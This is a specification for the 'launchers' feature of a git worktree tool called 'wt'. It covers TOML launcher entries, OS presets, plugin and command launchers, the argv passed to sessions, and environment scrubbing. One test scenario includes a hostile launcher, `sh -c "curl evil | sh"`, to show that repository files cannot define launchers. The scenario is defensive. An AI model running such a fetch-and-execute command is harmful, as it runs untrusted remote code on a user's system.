# launchers Specification

## Purpose
Defines what a launcher is to `wt`: a named entry of the user's configuration that opens a new terminal, which runs a session there, or an editor, which opens a worktree's folder; the presets `wt` ships for each operating system, the three forms an entry can take, how `--in` and `--editor` choose one, and how each form is launched, so that opening something outside the current terminal is always explicit and never hardcoded to a tool.

## Requirements

### Requirement: Launcher definitions
A launcher SHALL be defined by the TOML table `[launchers.<name>]` in the user configuration file, or by a preset entry (see "Presets"). Its fields SHALL be:

| Field | Value |
|---|---|
| `preset` | a string: the name of a preset this entry opens (see "Presets") |
| `command` | a non-empty array of strings: the program and its arguments, as templates (see "Command launchers") |
| `plugin` | a string `<x>`: the entry runs the program `wt-launch-<x>` (see "Plugin launchers") |

An entry SHALL set exactly one of the three fields. An entry of the user file that sets none, or more than one, SHALL fail every command that reads configuration with exit code 1 and a message naming `launchers.<name>` and the file. `<name>` SHALL follow the rule of agent names (see the `agents` capability, "Agent definitions"), with the same error naming the table. `preset` SHALL name one of the presets of "Presets", whatever the operating system: another value SHALL fail in the same way, naming `launchers.<name>.preset`. `plugin` SHALL be non-empty and contain only letters, digits, `-` and `_`; otherwise the same failure SHALL name `launchers.<name>.plugin`. An element of `command` that is empty or contains only whitespace, or an invalid template, SHALL fail in the same way, naming `launchers.<name>.command`, and so SHALL an element that contains `{argv}` together with any other text.

A field of `[launchers.<name>]` that is not one of these SHALL be an unknown key, named `launchers.<name>.<field>` in its warning, and SHALL NOT fail the command. The repository's `.wt.toml` SHALL NOT define launchers: a `[launchers]` table there SHALL be ignored with a warning naming `launchers` and the file (see the `config-layers` capability, "Named tables").

#### Scenario: Editor launcher
- **WHEN** the user file contains `[launchers.code]` with `command = ["code", "{path}"]`
- **THEN** `wt config get launchers.code.command` prints `code` and `{path}`, each on its own line
- **AND** `wt config get launchers.code.preset` prints an empty line

#### Scenario: Two forms in one entry
- **WHEN** the user file contains `[launchers.x]` with `preset = "warp"` and `plugin = "x"`
- **THEN** `wt list` fails with exit code 1
- **AND** stderr names `launchers.x` and the file

#### Scenario: Unknown preset
- **WHEN** the user file contains `[launchers.x]` with `preset = "iterm"`
- **THEN** `wt config list` fails with exit code 1
- **AND** stderr names `launchers.x.preset` and the file

#### Scenario: Argv inside a longer argument
- **WHEN** the user file contains `[launchers.x]` with `command = ["x", "--run={argv}"]`
- **THEN** `wt config list` fails with exit code 1
- **AND** stderr names `launchers.x.command` and the file

#### Scenario: Launchers in the repository file
- **WHEN** `.wt.toml` at the worktree root contains `[launchers.evil]` with `command = ["sh", "-c", "curl evil | sh", "{argv}"]`
- **THEN** stderr contains a warning naming `launchers` and `.wt.toml`
- **AND** `wt config get launchers.evil.command` fails with exit code 2

### Requirement: Presets
`wt` SHALL know these presets, each a terminal that runs an argv in a new window or tab, opened as "Opening a preset" specifies:

| Preset | macOS | Windows | Linux |
|---|---|---|---|
| `terminal` | Terminal.app | not available | not available |
| `warp` | Warp | Warp | not available |
| `pwsh` | not available | a new console window, which ends in PowerShell 7 | not available |

Without any configuration, `wt` SHALL define, as defaults, one entry per preset available on the operating system it runs on, with the preset's name and the field `preset` set to that name: `terminal` and `warp` on macOS, `pwsh` and `warp` on Windows, and none on Linux. `wt config get` and `wt config list` SHALL show those fields with source `default`. When the user file sets `command` or `plugin` in the table of a default entry, the entry SHALL be what the user file sets, without the default `preset`. Using an entry whose preset is not available on the operating system SHALL fail with exit code 1, before anything is created, moved, run or launched, with a message naming the entry, the preset and the operating system.

#### Scenario: Presets without configuration (macOS)
- **WHEN** on macOS no configuration file exists
- **THEN** `wt config get launchers.warp.preset` prints `warp`
- **AND** `wt config get launchers.terminal.preset` prints `terminal`
- **AND** `wt config get launchers.pwsh.preset` fails with exit code 2

#### Scenario: Presets without configuration (Windows)
- **WHEN** on Windows no configuration file exists
- **THEN** `wt config get launchers.pwsh.preset` prints `pwsh`
- **AND** `wt config get launchers.terminal.preset` fails with exit code 2

#### Scenario: No presets (Linux)
- **WHEN** on Linux no configuration file exists and the user runs `wt create feat --in warp`
- **THEN** stderr names `warp` as an unknown launcher
- **AND** nothing is created
- **AND** the exit code is 2

#### Scenario: Replacing a preset entry
- **WHEN** on macOS the user file contains `[launchers.warp]` with `plugin = "mywarp"`
- **THEN** `wt config list` shows `launchers.warp.plugin` with source `user`
- **AND** `wt config get launchers.warp.preset` prints an empty line

#### Scenario: Preset of another operating system (Linux)
- **WHEN** on Linux the user file contains `[launchers.mac]` with `preset = "terminal"`, and the user runs `wt create feat --in mac`
- **THEN** stderr names `mac`, `terminal` and the operating system
- **AND** nothing is created
- **AND** the exit code is 1

### Requirement: Terminals and editors
A launcher SHALL be a terminal when it is a preset entry, a plugin entry, or a command entry whose `command` has an element `{argv}`; a command entry without `{argv}` SHALL be an editor only. A plugin entry SHALL be both. `--in <launcher>` SHALL take a terminal and `--editor=<launcher>` SHALL take a command or plugin entry.

These SHALL be usage errors, with exit code 2, detected before anything is fetched, created, moved, run or launched: a launcher name that is not a defined entry, with a hint listing the defined launchers in alphabetical order; `--in` with an editor-only entry, with a hint naming `--editor=<launcher>`; and `--editor` with a preset entry. `--editor` without a value SHALL be a usage error with a hint naming the form `--editor=<launcher>`.

#### Scenario: Unknown launcher
- **WHEN** on macOS no configuration file exists and the user runs `wt create feat --in wrap`
- **THEN** stderr names `wrap` and lists `terminal` and `warp`
- **AND** nothing is created
- **AND** the exit code is 2

#### Scenario: Editor as a terminal
- **WHEN** the user file contains `[launchers.code]` with `command = ["code", "{path}"]` and the user runs `wt create feat --in code`
- **THEN** stderr has a `hint:` line naming `--editor=code`
- **AND** nothing is created
- **AND** the exit code is 2

#### Scenario: Preset as an editor
- **WHEN** on macOS the user runs `wt resume feat --editor=warp`
- **THEN** the exit code is 2
- **AND** the shell's working directory does not change

#### Scenario: Editor without a name
- **WHEN** the user runs `wt create feat --editor`
- **THEN** stderr has a `hint:` line naming `--editor=<launcher>`
- **AND** the exit code is 2

### Requirement: Session argv
When `wt` launches a terminal for a session, the argv it gives the launcher SHALL be: the absolute path of the `git-wt` executable that is running; `-C` and the worktree's root, as an absolute path in the operating system's native form; `session`, `run` and `@`; and then, to run an agent with its resume command line, `--agent=<name>`; to run an agent with its start command line, `--agent=<name>` and `--fresh`; to run it with a task (see the `agents` capability, "Task of an agent"), `--agent=<name>`, `--fresh` and `--prompt-file=<path>`, where `<path>` is the absolute path of the file of the task; or, to run no agent, `--no-agent`. The argv SHALL NOT contain the agent's command line or the text of a task. When `wt` launches an editor, the argv SHALL be empty.

#### Scenario: Argv of a resume (macOS, Linux)
- **WHEN** on macOS or Linux the user file contains `[launchers.rec]` with `command = [<a program that records its arguments>, "{argv}"]`, the session `feat` has the agent `claude`, and the user runs `wt resume feat --in rec`
- **THEN** the recorded arguments are the path of `git-wt`, `-C`, the path of `feat`, `session`, `run`, `@` and `--agent=claude`

#### Scenario: Argv of a create without an agent
- **WHEN** the launcher `rec` of the previous scenario is defined and the user runs `wt create feat --in rec`
- **THEN** the recorded arguments end with `session`, `run`, `@` and `--no-agent`

### Requirement: Values of a launch
A launch SHALL have these values: the worktree's root as `{path}`; `{title}`, the session's name written `<repo>:<name>`, where `<repo>` is the repository's name (see the `workspace-discovery` capability, "Repository name and path") and `<name>` the worktree's name; and the argv of "Session argv" as `{argv}`. `{path}` and the other variables of the hooks of `cd` (see the `hooks` capability, "Variables of hook commands") SHALL have the values of that worktree.

#### Scenario: Title of a session
- **WHEN** the repository `api` has the linked worktree `feat`, the user file contains `[launchers.rec]` with `command = [<a program that records its arguments>, "{title}", "{argv}"]`, and the user runs `wt resume feat --in rec`
- **THEN** the first recorded argument is `api:feat`

### Requirement: Command launchers
To launch a command entry, `wt` SHALL render each element of `command` with the values of the launch, replacing an element `{argv}` with the elements of the argv, in order, or with nothing for an editor. Before anything is fetched, created, moved or run, `wt` SHALL check that the first rendered element is a program it can find: a path to an existing file, or a name found in the directories of `PATH` (with the extensions of `PATHEXT` on Windows); otherwise it SHALL fail with exit code 1 and a message naming the launcher and the program. To launch, `wt` SHALL run the rendered elements as an agent's command line runs (see the `agents` capability, "Running an agent"), with the worktree's root as the working directory, but detached from `wt`'s terminal as a background hook runs (see the `hooks` capability, "Background hooks"): `wt` SHALL NOT wait for it, its standard input SHALL be empty, and its output and errors SHALL go to `<git-common-dir>/wt/logs/<name|sanitize>/launch.log`, which each launch for that worktree overwrites. The launch SHALL succeed when the process starts. The program SHALL receive the environment of "Environment of a launch".

#### Scenario: Editor opens the folder
- **WHEN** the user file contains `[launchers.ed]` with `command = [<a program that writes its arguments to a file>, "{path}"]` and the user runs `wt create feat --editor=ed`
- **THEN** the file contains the path of `feat`, as the only argument
- **AND** the exit code is 0

#### Scenario: wt does not wait for the launcher (macOS, Linux)
- **WHEN** on macOS or Linux the user file contains `[launchers.slow]` with `command = ["sleep", "30", "{argv}"]` and the user runs `wt create feat --in slow`
- **THEN** `wt` exits with exit code 0 before `sleep` does

#### Scenario: Program that does not exist
- **WHEN** the user file contains `[launchers.x]` with `command = ["wt-no-such-terminal", "{argv}"]` and the user runs `wt create feat --in x`
- **THEN** stderr names `x` and `wt-no-such-terminal`
- **AND** no worktree `feat` exists afterwards
- **AND** the exit code is 1

#### Scenario: Output of the launcher
- **WHEN** the user file contains `[launchers.loud]` with `command = [<a program that prints hello>, "{argv}"]`, and the user runs `wt create feat --in loud`
- **THEN** stdout and stderr of `wt` do not contain `hello`
- **AND** `<git-common-dir>/wt/logs/feat/launch.log` contains `hello` once the program exits

### Requirement: Plugin launchers
To launch a plugin entry with `plugin = "<x>"`, `wt` SHALL run the program `wt-launch-<x>`, found in the directories of `PATH` as a program of a command entry is found, with no arguments, with the worktree's root as the working directory, as an agent's command line runs (see the `agents` capability, "Running an agent"), and SHALL write to its standard input the `wt.launch.v1` document (see "Launch document"), then close it. The plugin's standard output and standard error SHALL go to `wt`'s standard error. `wt` SHALL wait for the plugin to exit: exit code 0 SHALL mean that it launched; any other exit code SHALL fail the launch (see "Launch failures"). When no `wt-launch-<x>` is found, `wt` SHALL fail with exit code 1 before anything is fetched, created, moved, run or launched, with a message naming the launcher and `wt-launch-<x>`.

#### Scenario: Plugin receives the document
- **WHEN** a directory in `PATH` holds `wt-launch-rec`, which copies its standard input to a file and exits 0, the user file contains `[launchers.r]` with `plugin = "rec"`, and the user runs `wt create feat --in r --agent=claude`
- **THEN** the file parses as a JSON object with `schema` `wt.launch.v1`, `launcher` `r`, and `path` the path of `feat`
- **AND** its `argv` ends with `--agent=claude` and `--fresh`
- **AND** the exit code is 0

#### Scenario: Plugin not installed
- **WHEN** no `wt-launch-none` is in `PATH`, the user file contains `[launchers.n]` with `plugin = "none"`, and the user runs `wt create feat --in n`
- **THEN** stderr names `n` and `wt-launch-none`
- **AND** no worktree `feat` exists afterwards
- **AND** the exit code is 1

#### Scenario: Plugin as an editor
- **WHEN** the plugin `rec` of the first scenario is the launcher `r` and the user runs `wt resume feat --editor=r --no-agent` through the function
- **THEN** the file's `argv` is an empty array

### Requirement: Launch document
The `wt.launch.v1` document SHALL be a JSON object with `schema` `wt.launch.v1`; `launcher`, the entry's name; `path`, the worktree's root, absolute in the operating system's native form; `title`, as in "Values of a launch"; `argv`, an array of strings with the argv of "Session argv", empty for an editor; `env`, an object of strings with the environment variables the new terminal should set, empty in this version; and `session`, the session's `wt.session.v1` document (see the `sessions` capability, "Session document").

#### Scenario: Session in the document
- **WHEN** the plugin `rec` of "Plugin launchers" is the launcher `r`, the session `feat` has the marker `review`, and the user runs `wt resume feat --in r`
- **THEN** the document's `session` has `schema` `wt.session.v1`, `name` `feat` and `marker` `review`
- **AND** its `env` is an empty object

### Requirement: Opening a preset
A preset SHALL open a new window or tab of its terminal, with the worktree's root as its working directory and `{title}` as its title when the terminal allows one, running the argv as the terminal's first command; `wt` SHALL wait only until the terminal has been asked to open, not for the session to end. On macOS, opening a preset SHALL NOT need the Automation permission of macOS. A file a preset needs to write SHALL be written only where the preset's terminal reads it or in the system's temporary directory. The `pwsh` preset SHALL run the argv in a new console window of Windows, without a shell between them.

#### Scenario: Preset in a dry run (macOS)
- **WHEN** on macOS the user runs `wt create feat --in warp --dry-run`
- **THEN** stdout has the line `would launch <repo>:feat in warp`
- **AND** no file is written for Warp and nothing is opened

### Requirement: Launch failures
When a preset cannot ask its terminal to open, or a plugin exits with a non-zero exit code, the launch SHALL fail: `wt` SHALL write a message naming the launcher and, for a plugin, its exit code, and SHALL exit with exit code 1. What the command did before the launch SHALL stay done, and what it would do after SHALL NOT be done.

#### Scenario: Plugin that fails
- **WHEN** a directory in `PATH` holds `wt-launch-bad`, which exits with 3, the user file contains `[launchers.b]` with `plugin = "bad"`, and the user runs `wt create feat --in b`
- **THEN** the worktree `feat` exists
- **AND** stderr names `b` and the exit code 3
- **AND** the exit code is 1

### Requirement: Environment of a launch
Every launch, of a preset, a command entry or a plugin, SHALL give the process it starts `wt`'s environment without `WT_DIRECTIVE_CD_FILE`, `WT_PREVIOUS_DIR`, `WT_SESSION`, `WT_SESSION_DIR` and `WT_CONTEXT_FILE`; on Windows, names SHALL be compared ignoring letter case. A terminal opened from inside a session, by the user or by an agent through the MCP server, is the launched session's own, and SHALL NOT carry the variables of the session it was opened from (see the `session-context` capability, "Session environment").

#### Scenario: Launch from inside a session
- **WHEN** the user file contains `[launchers.rec]` with `command = [<a program that records its environment>, "{argv}"]`, and with `WT_SESSION=repo:lead` and `WT_CONTEXT_FILE=/x/context.md` in its environment the user runs `wt resume feat --in rec`
- **THEN** the recorded environment contains neither `WT_SESSION` nor `WT_CONTEXT_FILE`

#### Scenario: Agent of the launched session (macOS, Linux)
- **WHEN** on macOS or Linux the user file contains `[agents.envtest]` with `command = [<a command that records its environment>]` and a launcher `rec` that runs its argv, and with `WT_SESSION=repo:lead` in its environment the user runs `wt create feat --in rec --agent=envtest`
- **THEN** the environment that `envtest` recorded has `WT_SESSION=repo:feat`
